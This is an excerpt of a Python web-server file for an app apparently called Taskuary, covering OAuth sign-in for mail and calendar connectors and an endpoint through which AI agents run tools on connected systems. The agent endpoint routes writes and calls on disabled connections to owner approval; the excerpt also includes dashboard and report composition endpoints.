              'signed_in_via': 'code' if f.get('device_code') else 'browser', 'signed_in_at': datetime.now().isoformat(timespec='seconds')}
    cfg = {**f['cfg'], **signed}
    store.save_connector({'ConnectorId': cid, 'Secret': t['refresh_token'], 'Active': 1}, ACTOR)
    store.merge_connector_config(cid, signed)
    # the account signed in is what the card reads: its mailbox, or for a Teams card its chats (the UPN a source names)
    chan = 'teams' if kind == 'teams' else 'email'
    had = next((s for s in store.list_sources(active_only=False) if s['Channel'] == chan
                and (s['Address'] or '').lower() == (who['account'] or '').lower()), None) if who['account'] else None
    if who['account'] and not had:
        store.save_source({'Channel': chan, 'Address': who['account'], 'ConnectorId': cid, 'Active': 1}, ACTOR)
    # ...and one that exists but was SWITCHED OFF comes back on: signing in is asking for this mailbox to be read, and a stale
    # inactive row left it unread while the card said signed in (setup trace, 2026-10-14)
    # ...and so does one held by a card that reads nothing (the catalogue's first Teams card, no sign-in): it comes here
    elif had and (not had.get('Active') or (had.get('ConnectorId') != cid and not _reads(had.get('ConnectorId')))):
        store.save_source({**had, 'Active': 1, 'ConnectorId': cid}, ACTOR)
    # WHO YOU ARE, from the account you just signed in with - one step less for a first-time owner, never over a name they set
    if who.get('name') or who.get('account'):
        mine = store.owner() or {}
        if not mine.get('owner') or mine.get('owner') == 'the owner':
            try: put_owner(OwnerBody(name=who.get('name') or who['account'].split('@')[0], email=who.get('account') or None))
            except Exception as e: logger.debug(f'ms signin: the owner was not named from the account - {e}')
    store.audit('connector', cid, 'ms_signin', ACTOR, detail={'account': who['account']})
    if kind != 'teams':
        from . import firstrun
        firstrun.mailbox_seen(store, cid, who['account'], msauth.mail_counts(t['access_token']))
    from . import peoplesearch
    peoplesearch.forget()                     # a sign-in that now reads contacts is asked by the next search, not in ten minutes
    from .docsync import sync_connections
    sync_connections(store, ACTOR)
    # signed in = connected: the first sync starts now, so mail is on the Timeline by the time
    # the card has finished saying "signed in" - not ten minutes later, or never until Sync now
    threading.Thread(target=_poll_reports, kwargs={'what': 'syncing'}, daemon=True).start()
    return {'status': 'ok', **who, 'syncing': True}

class GoogleFilesBody(BaseModel):
    on: bool = True


@app.post('/api/connectors/{cid}/google/files')
def google_files(cid: int, body: GoogleFilesBody):
    """Allow saving files on the Gmail card: where the browser goes to sign in again asking for drive.file as well (or, off, without
    it). The exchange happens on the way back (google_files_callback); the page gets only the link."""
    from . import fileaccess
    try: return {'url': fileaccess.google_url(store, cid, cfg['server'], body.on)}
    except LookupError as e: raise HTTPException(404, str(e))
    except ValueError as e: raise HTTPException(409, str(e))


@app.get('/api/google/files/callback', response_class=HTMLResponse)
def google_files_callback(code: str = None, state: str = '', error: str = None):
    """Google sends the browser back here. Outside the token gate like every OAuth return: it proves itself with the one-time state
    google_files issued, the refresh token never reaches a page, and the tab only says whether it worked (escaped, under a CSP)."""
    from . import fileaccess
    ok, msg = fileaccess.google_callback(store, cfg['server'], code, state, error)
    return _oauth_tab(ok, msg)


def _oauth_tab(ok: bool, msg: str, head: str = '', tail: str = 'You can close this tab and go back to Taskuary.') -> HTMLResponse:
    from html import escape as _esc
    return HTMLResponse(f'<!doctype html><meta charset=utf-8><title>Taskuary</title><body style="font:15px system-ui;padding:40px;color:#262521;background:#f6f4f1">'
                        f'<p style="font-weight:700">{_esc(head or ("Done" if ok else "Not changed"))}</p><p>{_esc(str(msg))}</p>'
                        + (f'<p style="color:#6e685f">{_esc(tail)}</p>' if tail else ''),
                        headers={'Content-Security-Policy': "default-src 'none'; style-src 'unsafe-inline'", 'Cache-Control': 'no-store'})


class FlowBody(BaseModel):
    flow: str = ''


# SIGN IN WITH GOOGLE, on the Gmail card (googlecal.py): mail, calendar and contacts on the install's own Google client
@app.get('/api/connectors/{cid}/google/calendar')
def google_calendar_state(cid: int):
    """What the card's Google box says (googlecal.state): a client to sign in with or not, signed in, lapsed, read-only - and its one line."""
    from . import googlecal
    try: return googlecal.state(*googlecal._gmail(store, cid))
    except LookupError as e: raise HTTPException(404, str(e))


@app.post('/api/connectors/{cid}/google/calendar')
def google_calendar_signin(cid: int):
    """Where the browser goes to allow the mail, the calendar and the contacts, and the flow the card polls. No Google client on the card: 409, in words."""
    from . import googlecal
    try: return googlecal.start(store, cid, cfg['server'])
    except LookupError as e: raise HTTPException(404, str(e))
    except ValueError as e: raise HTTPException(409, str(e))


@app.post('/api/connectors/{cid}/google/calendar/poll')
def google_calendar_poll(cid: int, body: FlowBody):
    from . import googlecal
    return googlecal.poll(body.flow)


@app.post('/api/connectors/{cid}/google/calendar/cancel')
def google_calendar_cancel(cid: int, body: FlowBody):
    from . import googlecal
    googlecal.cancel(body.flow)
    return {'ok': True}


@app.get('/api/google/calendar/callback', response_class=HTMLResponse)
def google_calendar_callback(code: str = None, state: str = '', error: str = None):
    """Google's return, outside the token gate like google_files_callback: the one-time state is its proof, the token stays here."""
    from . import googlecal
    return _oauth_tab(*googlecal.callback(store, cfg['server'], code, state, error))


@app.get('/api/connectors/{cid}/ms/adminlink')
def ms_adminlink(cid: int, meetings: bool = False, acropora: bool = False,
                 client_id: str = "", tenant_id: str = ""):
    """The admin-approval link on demand - for the person who knows in advance that IT has to say yes.
    `meetings`: with the transcripts' scopes as well, on the sign-in this Teams card reads with (its own, or the Outlook card's)."""
    from . import channels, meetings as mt, msauth
    c = _ms_card(cid)
    ccfg = channels.graph_creds(store, store.get_connector(cid, with_secret=True))[0] if meetings else json.loads(c.get('ConfigJson') or '{}')
    if acropora and not meetings:
        ccfg.update(msauth.acropora_app(c['Type']))
    elif client_id and not meetings:
        why = msauth.check_app(client_id, tenant_id)
        if why: raise HTTPException(409, why)
        ccfg.update(client_id=client_id, tenant_id=tenant_id)
    want = msauth.scopes_for(ccfg.get('_kind') or c['Type'], bool(ccfg.get('allow_files'))) + (f' {mt.SCOPES}' if meetings else '')
    try: return {'url': msauth.admin_consent_url(ccfg, want)}
    except RuntimeError as e: raise HTTPException(409, str(e))

@app.get('/api/connectors/{cid}/ms/access')
def ms_access(cid: int):
    """Whose Microsoft permission this card reads with - a sign-in or a company app - and what it needs against what it holds (msaccess)."""
    from . import msaccess
    c = store.get_connector(cid)
    if not c: raise HTTPException(404, 'no such connection')
    return msaccess.access(store, c)

@app.post('/api/connectors/{cid}/ms/signout')
def ms_signout(cid: int):
    """Forget the sign-in: the refresh token goes, the card turns off, admin fields stay."""
    c = store.get_connector(cid)
    if not c: raise HTTPException(404, 'connector not found')
    cfg = json.loads(c.get('ConfigJson') or '{}')
    for k in ('auth', 'account', 'name'): cfg.pop(k, None)
    from . import recentlydeleted                     # at once, with the page's Undo (recentlydeleted.py)
    out = recentlydeleted.sign_out(store, cid, c.get('Name') or c['Type'], cfg)
    store.audit('connector', cid, 'ms_signout', ACTOR, detail={'type': c['Type']})
    from .docsync import sync_connections
    sync_connections(store, ACTOR)
    return {'ok': True, **out}

@app.post('/api/platform/macos/open-settings')
def macos_open_settings(body: dict):
    """Open one of two System Settings panes the Apple Messages card walks the owner through.
    The pane is an enum mapped to a fixed URL on this side - the browser never sends a URL."""
    from . import imessage
    pane = (body or {}).get('pane')
    if pane not in imessage.PANES: raise HTTPException(422, f'unknown pane: {pane}')
    try: return imessage.open_settings(pane)
    except imessage.SetupError as e: return {'ok': False, 'detail': str(e), 'setup': e.setup}

@app.post('/api/platform/macos/probe')
def macos_probe(body: dict):
    """The Automation consent check: a non-sending Apple Event to Messages.app. Run only after
    the card has explained that macOS is about to ask - nothing is sent either way."""
    from . import imessage
    what = (body or {}).get('what')
    if what != 'messages_automation': raise HTTPException(422, f'unknown probe: {what}')
    try: return imessage.automation_probe()
    except imessage.SetupError as e: return {'ok': False, 'detail': str(e), 'setup': e.setup}
    except Exception as e: return {'ok': False, 'detail': str(e)[:500]}

@app.post('/api/tools/run')
def tool_run(body: dict, request: Request):
    """The agents' hands on your other systems: run ONE query/script through a connection
    the owner marked as a tool, and get the raw output back (no AI pass, no timeline row).
    Same executors the Reports tab uses, same saved credentials - so an agent working a
    task can look something up in SQL Server, run a script on a box, or call an MCP tool.
    Catalog cards exist from first launch (winrm/mssql already have the tool role in
    DEFAULT_ROLES) even when the owner never connected them - off means off. A connection
    without the 'tool' role also refuses, and so does one whose Authority sits below what
    the executor needs - running PowerShell on a box is 'admin', reading a table is 'read'."""
    t = (body or {}).get('type')
    from .reports import as_taken
    try: body = as_taken(body)                   # ...judged, proposed and run as the one call its executor takes
    except ValueError as e: raise HTTPException(422, str(e))
    if t not in REGISTRY:
        from .docsync import not_a_tool
        raise HTTPException(422, not_a_tool(store, t, guard.session_tid(cfg['server'], request.headers)))
    from .reports import card_of, query_only, OWN_RECORDS
    from . import scopes
    # ...TASKUARY'S OWN CERTIFIED FIGURES ARE READ WITH NO CARD (semantic.py): no card holds them, and "has no connection card" refused every
    # agent told to fetch one with this call
    if t in OWN_RECORDS: return _tool_ran(t, None, body, ACTOR, request)
    connector_id = (body or {}).get('connector_id')
    from .reports import runs_on, tool_card
    try: int(connector_id or 0)
    except (TypeError, ValueError): raise HTTPException(422, 'connector_id must be a number')
    # ...A CALL THAT NAMES WHERE IT READS RUNS ON THE CARD THAT POINTS THERE (the owner, 2026-12-14: "Why does the agent not ask me to add it no?"
    # - a call naming another server had it dropped (query_only) and ran on his one SQL card's own; the agent wrote its own script instead):
    # of his cards of its type, the one whose saved connection is that place - none, and it is his Connect card for another card there
    from .docsync import at_words, named_place, points_at, where_of
    if (where := named_place(t, body, kin := store.connectors_by_type(card_of(t)))):
        from .workstreams import may_use
        wtid0 = guard.session_tid(cfg['server'], request.headers)
        at = [c for c in kin if points_at(c, where) and may_use(store, wtid0, c['ConnectorId'])]
        if connector_id and not any(c['ConnectorId'] == int(connector_id) for c in at):
            from .agenttools import refusal
            raise HTTPException(422, refusal(f"connector_id {connector_id} does not point at {at_words(where_of(card_of(t), where))}",
                                             f"call it again with connector_id {at[0]['ConnectorId']}, the card that does" if at
                                             else 'call it again without connector_id, and it raises his Connect card for a card there'))
        if not at and guard.scope_of(cfg['server'], request.headers) == guard.AGENT:
            from .connectorcatalog import by_type
            name = (by_type(card_of(t)) or {}).get('title') or card_of(t)
            return _agent_proposes(request, t, None, {**body, 'connect': where},
                                   f"reads {at_words(where_of(card_of(t), where))}, where no {name} card of his points - his Connect adds that card, and it runs once it tests green")
        if not at:
            raise HTTPException(422, f"no {card_of(t)} card points at {at_words(where_of(card_of(t), where))} - add one under {words.name('connections')}")
        if not connector_id:
            connector_id = next((c for c in at if c.get('Active') and 'tool' in store_mod.roles_of(c)), at[0])['ConnectorId']
            body = {**body, 'connector_id': connector_id}
    # ...A READ THAT NAMES NONE OF SEVERAL IS TRIED ON EACH (the owner, 2026-12-28: "it should check if we have mutliple connectors from one card that
    # any of them to work"), its own profile's first. Never a write: that lands where it was named, or is asked which
    if not connector_id:
        from .reports import tool_choices
        on = guard.session_tid(cfg['server'], request.headers)
        if len(several := tool_choices(store, t, on)) > 1 and scopes.kind_of(t, body, None, store, on) == 'read':
            return _first_to_answer(t, several, body, request)
    try: conn = tool_card(store, t, connector_id, guard.session_tid(cfg['server'], request.headers))
    except ValueError as e: raise HTTPException(422, str(e))
    # ...a number that is no card is said as that: "no connection card an owner turned on" was untrue of a card standing on
    if connector_id and not conn:
        from .agenttools import echo, refusal
        raise HTTPException(404, refusal(f'there is no connection {echo(connector_id)}', 'call it again with the connector_id of one of them',
                                         see=('list_systems', 'lists them')))
    if conn and not runs_on(conn, card_of(t)):
        raise HTTPException(422, f'connector {connector_id} is {conn.get("Type")}, not {card_of(t)}')
    if not conn:
        # no card is not 'nothing to check' - it is nothing the owner ever switched on. Types with no
        # card (sqlite, local_file, agent, rest) used to run for anyone holding the API: any file on
        # disk, any database, another agent run (audit 2026-09-02)
        # ...said with the way on (the owner's rules, part 4): "it is not an agent tool" alone left the agent nothing to try
        from .agenttools import refusal
        raise HTTPException(403, refusal(f'{t} has no connection card an owner turned on - it is not an agent tool',
                                         "work it with your session's own tools, or on one of his systems", see=('list_systems', 'lists them')))
    # ...AND ON AN ACCOUNT OF ANOTHER PROFILE, the one card that moves the task there (workstreams.may_use, the one wall): nothing runs
    if (wtid := guard.session_tid(cfg['server'], request.headers)) and (
            m := hub_ws.move_card(store, wtid, conn['ConnectorId'], proposals_words(t, conn, body))):
        if not m['review']: raise HTTPException(403, m['says'])
        return JSONResponse({'ok': True, 'queued': True, 'review': m['review'], 'says': m['says']}, status_code=202)
    # ...AN AGENT'S POST ON A NETWORK NOT CONNECTED is its card all the same, Connect where Post would be (outbound.review_connect): "the
    # connection is off - turn it on" sent the agent to say in words what the card's own Connect does (design round 2, 2026-11-18)
    # ...AND ANY CALL ON A CONNECTION SWITCHED OFF is a card whose press switches it on and runs it - its Connect where it is not set up
    # (the owner, 2026-11-25: "it should find a way around it"): one card per connection per task, never a pile of them
    if not conn.get('Active') and conn.get('Type') != 'handbook' and guard.scope_of(cfg['server'], request.headers) == guard.AGENT:
        name = conn.get('Name') or t
        if str((body or {}).get('task_id') or '').isdigit() and (up := _off_card(int(body['task_id']), conn['ConnectorId'])):
            return JSONResponse({'ok': True, 'queued': True, 'already': True, 'review': up,
                                 'says': f"The card for {name}, which is switched off, is already up on this task - nothing was run. Go on with "
                                         "the rest; it runs when he presses it."}, status_code=202)
        from .connectorcatalog import set_up
        return _agent_proposes(request, t, conn, body, scopes.reaches(t, body) or f"runs on {name}, which is switched off - his press switches it on",
                               signin=not set_up(conn, store.list_sources()))
    if not conn.get('Active') and conn.get('Type') == 'handbook':
        from .handbook import OFF
        raise HTTPException(403, OFF)
    if not conn.get('Active'):
        from .agenttools import refusal
        raise HTTPException(403, refusal(f"the {t} connection is off - only the owner turns it on, under {words.name('connections')}",
                                         'go on with what is connected', see=('list_systems', 'lists it')))
    if 'tool' not in store_mod.roles_of(conn) and guard.scope_of(cfg['server'], request.headers) != guard.AGENT:
        raise HTTPException(403, f'the {t} connection is not marked as an agent tool ({words.card(t)} → Role)')
    hub_tools = {'handbook_search', 'handbook_write', 'handbook_vote',
                 'hub_search', 'hub_write', 'hub_vote', 'hub_comment', 'hub_page', 'hub_verify'}
    actor = _hub_actor(request, (body or {}).get('author')) if t in hub_tools else ACTOR
    standing = False
    # A send needs an owner approval or a saved permission matching the connection and action (the owner, 2026-10-25): a post, an invoice sent, an order, an MCP tool its server does not call
    # read-only - each waits as a proposal on the agent's own task, at any Authority, and the owner's press runs it. Before the scope
    # check on purpose: at read, the proposal was always the road, and the refusal only said so.
    if guard.scope_of(cfg['server'], request.headers) == guard.AGENT:
        tool = _mcp_tool(conn, body) if t == 'mcp' else None
        # ...and what the rulebook walls (his saved script) runs for no agent's call, a card for it or not - said with the way on
        from . import presspolicy as pp
        # ...judged with his stored facts (scopes.kind_of): somebody else's code he never pressed, a call past his spending limit for this task
        on = wtid if wtid is not None else (body or {}).get('task_id')
        if pp.outcome(k := scopes.kind_of(t, body, tool, store, on)) == pp.NEVER:
            from .agenttools import refusal
            raise HTTPException(403, refusal(pp.why(k), pp.way_on(k)))
        why = scopes.reaches(t, body, tool, store, on)
        # ...and a wait his stored fact decides is said on its card, in the rulebook's words - his card never reads as a plain look-up
        if why and k in ('spend', 'unknown') and scopes.needs(t) == 'read': body = {**body, 'why': ' - '.join(x for x in (f'it {why}', str(body.get('why') or '').strip()) if x)}
        # ...unless he trusts the repository it acts on: the switch his pushes there already go by, the same answer as the shell's (shellgate.may)
        from . import shellgate
        if t in scopes.CODE_HOST and (card := shellgate.repo_card(store, (body or {}).get('repo'))) and card['ConnectorId'] == conn['ConnectorId']                 and shellgate.may(card, t): why = ''
        from . import permissions
        if why and k == 'send_connector' and (scope := permissions.connector(t, conn, body)) and permissions.allows(store, on, [{'permission': scope}], ''):
            _own_task_only(request, int(on))
            standing, why = True, ''
        if why and t in scopes.REACHES: return _agent_proposes(request, t, conn, body, why)
        # ...and a change above the card's Authority is the same proposal (docsync.agent_systems tells the agent so): the 403 below said
        # "raise it under the card", a step only the owner can take, and lit nothing for them to press. So is a call on a connection he
        # never marked as an agent tool: "not marked as an agent tool (its card -> Role)" was the same sentence the agent could only pass on
        if t != 'connection' and 'tool' not in store_mod.roles_of(conn):
            return _agent_proposes(request, t, conn, body, f"runs on {conn.get('Name') or t}, which is not marked as an agent tool")
        if not scopes.allows(conn, t):
            return _agent_proposes(request, t, conn, body, f"needs {scopes.needs(t)} Authority on {conn.get('Name') or t}, which is set to "
                                                           f"{scopes.scope_of(conn)}")
        # ...AND EVERY OTHER WRITE, at any Authority (the owner, 2026-11-25: "to write to the systems or any connector should require approval
        # mechanically"): a file saved, a bill, a record, a command on a box. A SQL statement that is not provably a read is one, on every SQL
        # card (scopes.kind_of -> databases.kind), and its card's press commits it (proposals._run) - the agent's own call only ever reads
        if why: return _agent_proposes(request, t, conn, body, why)
    try:
        scopes.require(conn, t)
    except PermissionError as e:
        store.audit('tool', conn['ConnectorId'], 'run_refused', actor, detail={'type': t, 'scope': scopes.scope_of(conn)})
        raise HTTPException(403, str(e))
    return _tool_ran(t, conn, body, actor, request, wtid, author=t in hub_tools, standing=standing)

def _first_to_answer(t: str, cards: list, body: dict, request: Request):
    """A read run on each of `cards` until one answers, that one named with its answer - two databases may both have the table, and which
    was read is part of what it says. None answering, each one's own words."""
    from .agenttools import Unran, one_line, refusal, steps_of
    from .docsync import choices
    said, signin, out = [], None, None
    for c in cards:
        try: out = tool_run({**body, 'connector_id': c['ConnectorId'], '_trying': True}, request)
        except HTTPException as e: out = {'ok': False, 'error': str(e.detail)}
        if not isinstance(out, dict): return out
        if out.get('ok'):
            rest = [x for x in cards if x is not c]
            return {**out, 'headline': f"{out.get('headline') or ''} - read on connection {choices([c])}, not on {choices(rest)}".removeprefix(' - ')}
        if out.get('signed_out'): signin = signin or c
        said.append(f"{choices([c])}: {one_line(steps_of(str(out.get('error') or 'it did not answer').strip())[0])[:400]}")
    if signin: return tool_run({**body, 'connector_id': signin['ConnectorId']}, request)       # ...his Connect card, only once no other could answer
    return Unran({'ok': False, 'error': refusal(f"none of his {len(cards)} connections answered - {'; '.join(said)}", 'where their words name what is wrong with the call, make it again right')},
                 getattr(out, 'cause', None), getattr(out, 'on', None))


def _tool_ran(t: str, conn, body: dict, actor: str, request: Request, wtid=None, author: bool = False, standing: bool = False) -> dict:
    "One tool call run, on the card checked (`conn`; None for Taskuary's own records, reports.OWN_RECORDS), and audited - its rows, or why not."
    from . import agentmarket, scopes
    from .reports import query_only
    try:
        # the body says WHAT to run, never WHERE: a base_url/account/server in it used to override the
        # card's, sending the card's token to a host of the caller's choosing (reports.query_only)
        # ...and the card checked above is the card that runs: query_only drops connector_id, which fell back to the first of the type
        tool_cfg = {**{k: v for k, v in query_only(body).items() if k != '_trying'}, 'type': t, **({'connector_id': conn['ConnectorId']} if conn else {})}
        if t in ('calendar', 'kb_search'): tool_cfg['_task'] = wtid           # ...whose call: an agent's reads its own profile's calendars (calendar.agenda)
        if t in agentmarket.CALLS: tool_cfg['_task'] = wtid if wtid is not None else (body or {}).get('task_id')     # ...whose dollars it spends (agentmarket.left)
        if author: tool_cfg['_task'] = wtid                    # ...and its own profile's Hub, an entry it writes filed under its task
        # Only the owner or a matching saved permission can commit at write authority.
        tool_cfg['_write'] = ((standing or guard.scope_of(cfg['server'], request.headers) != guard.AGENT) and scopes.kind_of(t, tool_cfg) != 'read'
                              and scopes.rank(scopes.scope_of(conn or {})) >= scopes.rank('write'))
        # The token decides who spoke. A tool payload cannot claim to be the owner or
        # another agent, even though the executor accepts an author for internal calls.
        if author: tool_cfg['author'] = actor
        from . import databases
        import time as clock
        started = clock.monotonic()
        report = system_ran(t, resolve_cfg(store, tool_cfg))
        head, out = pair(report)
        meta = {}
        if t in ('database', 'mssql', *databases.ENGINES) and not tool_cfg['_write']:
            meta = {'completeness': 'unknown', 'delivered': None, **getattr(report, 'metadata', {}),
                    'elapsed_ms': round(1000 * (clock.monotonic() - started), 2)}
    except Exception as e:
        # ...in the words every Taskuary tool's failure takes (agenttools.failed): a field it needs and was not given is named, never "'query'"
        from .agenttools import Unran, failed
        store.audit('tool', (conn or {}).get('ConnectorId', 0), 'run_failed', actor, detail={'type': t, 'error': str(e)[:300]})
        # ...A SIGN-IN THAT RAN OUT IS HIS CONNECT CARD, as a connection switched off is (the owner, 2026-12-28: "it should bring up the card???" -
        # his LinkedIn token expired, and its agent wrote him directions). Its own Test says which: a 401 is a missing scope on some systems
        from .channels import test_connector
        from .connectorcatalog import signed_out
        from .say import turned_away
        if conn and guard.scope_of(cfg['server'], request.headers) == guard.AGENT and str(body.get('task_id') or '').isdigit() and turned_away(e):
            test_connector(store, conn['ConnectorId'])
            if signed_out(now := store.get_connector(conn['ConnectorId']) or {}):
                if body.get('_trying'): return {'ok': False, 'error': str(e), 'signed_out': True}
                name = conn.get('Name') or t
                if (up := _off_card(int(body['task_id']), conn['ConnectorId'])):
                    return JSONResponse({'ok': True, 'queued': True, 'already': True, 'review': up,
                                         'says': f"{name} needs him to sign in again, and its card is already up on this task - nothing was run."}, status_code=202)
                return _agent_proposes(request, t, now, body, f"runs on {name}, which needs him to sign in again", signin=True)
        mine = {k: v for k, v in body.items() if k != 'task_id' and not k.startswith('_')}       # ...the call as its agent made it, nothing of the door's
        from .docsync import other_roads
        why = failed('run_system', e, {**mine, 'type': t, 'connector_id': (conn or {}).get('ConnectorId')})                  # ...its step a call that works
        return Unran({'ok': False, 'error': '\n'.join(filter(None, [why, '' if body.get('_trying') else other_roads(store, conn, wtid if wtid is not None else body.get('task_id'))]))},
                     e, (conn or {}).get('Type'))
    store.audit('tool', (conn or {}).get('ConnectorId', 0), 'run', actor, detail={'type': t, 'headline': str(head)[:200]})
    from . import presspolicy
    presspolicy.spend(store, wtid, t, actor)               # ...what it spent, on its task (presspolicy.over reads it)
    # ...whole: cut here at 20,000 with nothing said, the agent's own cap (agenttools._out) then said "of 20,000" for an answer of 50,000
    return {'ok': True, 'headline': head, 'output': out or '', **({'query_result': meta} if meta else {})}

def proposals_words(t: str, conn: dict, body: dict) -> str:
    "An agent's connector call in the words its card would say it (proposals.tool_words) - the `then` of the card that stands in its way."
    from . import proposals
    from .reports import query_only
    return proposals.tool_words(store, {**query_only(body), 'type': t, 'connector_id': conn['ConnectorId']})

def _mcp_tool(conn, body):
    """The MCP tool an agent named, as its one verdict reads ({'sends': bool|None}) - None when the server cannot be asked or does not list it,
    which scopes.reaches reads as "not read-only": a tool that cannot say what it is waits for the owner."""
    from .mcp import list_tools
    from .reports import query_only, resolve_cfg
    try: hit = next((x for x in list_tools(resolve_cfg(store, {**query_only(body), 'type': 'mcp', 'connector_id': conn['ConnectorId']}))
                     if x['name'] == (body or {}).get('tool')), None)
    except Exception as e:
        logger.info(f'mcp tool list for an agent call failed ({e}) - it waits for the owner'); return None
    if not hit: return None
    # ...and what it is is the ONE verdict every road reads (sendfilter.sends): his correction, its server's own annotation, else the send
    # filter's judgement of its own words, kept - a read its server never marked runs here as it does on his CLI's server
    from . import sendfilter
    try: v = sendfilter.sends(store, conn.get('Name') or 'mcp', {'name': hit['name'], 'description': hit.get('description') or '',
                                                                 'annotations': hit.get('annotations') or ({'readOnlyHint': True} if hit.get('read_only') else {})})
    except Exception as e:
        logger.info(f'mcp tool not judged for an agent call ({e}) - it waits for the owner'); return None
    return {'sends': v}

# what an agent may not put on a proposal: where it runs is the card's, and a workflow's own resume or a close-out is Taskuary's
_NOT_PROPOSED = ('task_id', 'why', 'action', 'flow_run', 'closeout', '_write', 'permission_offer', 'signin')

def _off_card(tid: int, cid: int) -> int | None:
    "The card waiting on task `tid` for a call on connection `cid` - the one a second call on it while it is off stands behind."
    for r in store._rows("SELECT ReviewId, DraftText FROM review WHERE TaskId=? AND Kind='action' AND Status='pending' ORDER BY ReviewId", (tid,)):
        try: p = json.loads(r.get('DraftText') or '{}')
        except ValueError: continue
        if p.get('action') == 'run_tool' and str(p.get('connector_id')) == str(cid): return r['ReviewId']
    return None


def _agent_proposes(request: Request, t: str, conn: dict, body: dict, why: str, signin: bool = False):
    """An agent's call that would reach a person, filed as a run_tool proposal on its OWN task (proposals.queue): 202 with the review
    the owner presses. Nothing ran. No task named is a refusal that says how, never a silent drop."""
    from . import proposals
    from .reports import query_only
    tid = (body or {}).get('task_id')
    if not str(tid or '').isdigit():
        raise HTTPException(422, f"this {why} - so it waits for the owner's press on your task. Send task_id ($TASKUARY_TASK) with "
                                 'the call and it is filed there as a proposal; nothing is sent until they press Approve.')
    tid = int(tid)
    _own_task_only(request, tid)
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    p = {**{k: v for k, v in query_only(body).items() if k not in _NOT_PROPOSED},
         'action': 'run_tool', 'type': t, **({'connector_id': conn['ConnectorId']} if conn else {}), 'why': str((body or {}).get('why') or '')[:300],
         **({'signin': True} if signin else {})}           # ...waits on his sign-in, not his yes: outbound.waits_on runs it once that works
    # ...A WRITE ASKED THROUGH run_system IS HANDED BACK TO propose'S ROAD (agenttools; the design audit, 2026-11-27): one road to the card, whose
    # rules - its step after the press, its `replaces`, nothing raised under a standing question - hold for it too
    if (body or {}).get('_hand'): return {'ok': True, 'write': p}
    # ...AND A CALL MADE FROM ITS SHELL (curl) WAITS AT ITS CARD AS A TOOL'S DOES (the design review, 2026-12-01): its agent at work in its turn
    # hears what came of his press as this call's answer - nothing of its own goes on under the card meanwhile; asked for while a card of
    # its task waits, it takes its place in the task's line first (agenttools.in_line)
    from . import agenttools
    s = agenttools.holder(store, tid, 'run_system')
    with agenttools.in_line(store, tid, s, f'the {t} call', kept=True) as no:
        if no: raise HTTPException(409, no.words)
        q = proposals.queue(store, tid, p, 'agent', refused=(miss := []))
        if not q: raise HTTPException(403, proposals.refusal_line(miss[0] if miss else ''))
        store.audit('tool', (conn or {}).get('ConnectorId', 0), 'run_proposed', 'agent', detail={'type': t, 'task': tid, 'review': q['reviewId']})
        if s: return json.loads(agenttools.came(store, [q['reviewId']], agenttools.wait_for(store, tid, [q['reviewId']], lambda: not getattr(s, 'alive', False))))
    # ...and with no turn at work to wait in: not done - its card waits for his press, with why it is a card (the one shape, agenttools.shaped)
    return JSONResponse(json.loads(agenttools.shaped(not_done=f"rv{q['reviewId']} waits for his press: this {why} - nothing was sent",
                                                     next="my_task lists the task's cards and what came of each", review=q['reviewId'])), status_code=202)

@app.post('/api/reports/compose')
def report_compose(body: dict):
    """Say what you want in English; get a report config back, or the questions that stand
    between here and one. Nothing is saved - the answer goes into the same builder the owner
    would have filled in by hand, and Preview runs it for real before anything is scheduled."""
    from .compose import compose
    out = compose(store, (body or {}).get('ask') or '', _llm(), (body or {}).get('answers'),
                  exclude_types=('zoho_monthly_invoices',))
    if out.get('config'):
        store.audit('report', 0, 'compose', ACTOR, detail={'ask': ((body or {}).get('ask') or '')[:300],
                                                           'type': out['config'].get('type'),
                                                           'confidence': out.get('confidence')})
    return out


# ── DASHBOARDS (dashboards.py): a report you look at - set up with AI like one, run with none ──
@app.post('/api/dashboards/compose')
def dashboard_compose(body: dict):
    """Say what you want to see; get a dashboard spec (sources + preset components) back, or the questions first. Nothing is
    saved - the page previews it over real rows and the owner saves it."""
    from .compose import compose_dashboard
    out = compose_dashboard(store, (body or {}).get('ask') or '', _llm(), (body or {}).get('answers'))
    if out.get('config'):
        store.audit('report', 0, 'compose_dashboard', ACTOR, detail={'ask': ((body or {}).get('ask') or '')[:300], 'confidence': out.get('confidence')})
    return out

@app.post('/api/dashboards/tile')
def dashboard_tile(body: dict):
    """ONE SENTENCE, ONE TILE (the owner, 2026-11-06): {config: the dashboard as it stands, said: the sentence, current: the tile it
    rewrites} -> {component} or {error} in plain words for under the sentence. Nothing is saved - the page draws it and Save keeps it.
    The rows it binds against are the sources' own, read here; the demo reads only Taskuary's own tables."""
    from .compose import compose_tile
    from . import dashboards, demo
    b = body or {}
    spec = b.get('config') if isinstance(b.get('config'), dict) else {}
    srcs = [s for s in spec.get('sources') or [] if isinstance(s, dict)]
    read = [s for s in srcs if s.get('type') == 'taskuary_data'] if demo.enabled() else srcs
    try: data = dashboards.peek(store, {'sources': read}) if read else None
    except Exception as e:
        logger.info(f'dashboard tile: its sources could not be read - {e}'); data = None
    try:
        from .llm import build_llm
        llm = build_llm(store, job='report')
    except Exception: llm = None
    return compose_tile(store, spec, b.get('said') or '', llm, b.get('current') if isinstance(b.get('current'), dict) else None, data)

@app.post('/api/dashboards/preview')
def dashboard_preview(body: dict):
    """Run a spec's sources for real, without saving it: the rows the page draws, and what would draw empty."""
    from . import dashboards
    spec = (body or {}).get('config') or {}
    ok, why = dashboards.validate(spec, store)
    if not ok: raise HTTPException(422, why)
    data = dashboards.collect(store, spec)
    return {'data': data, 'problems': dashboards.problems(spec, data)}

@app.get('/api/dashboards/templates')
def dashboard_templates():
    """The built-in dashboards New dashboard offers in one press (dashboards.TEMPLATES) - what the End of day checkup is to reports."""
    from . import dashboards
    return {'templates': dashboards.templates()}

@app.get('/api/dashboards/templates/{key}')
def dashboard_template(key: str):
    """One built-in dashboard, drawn over this install's own rows: its sources are Taskuary's tables, read locally and deterministically,
    so it is shown at once (a GET - the demo shows it too) and saved like any draft."""
    from . import dashboards
    t = dashboards.template(key)
    if not t: raise HTTPException(404, 'no such dashboard template')
    data = dashboards.collect(store, t['config'])
    return {**t, 'config': dashboards.with_said(t['config']), 'data': data, 'problems': dashboards.problems(t['config'], data)}

@app.get('/api/dashboards/{sid}')
def dashboard_get(sid: int):
    """A saved dashboard: its spec, its last run's rows (None before the first run) and what would draw empty."""
    from . import dashboards
    src = store.get_source(sid)
    cfg = dashboards.cfg_of(src)
    if not src or not dashboards.is_dashboard(cfg): raise HTTPException(404, 'dashboard not found')
    data = dashboards.last(store, sid)
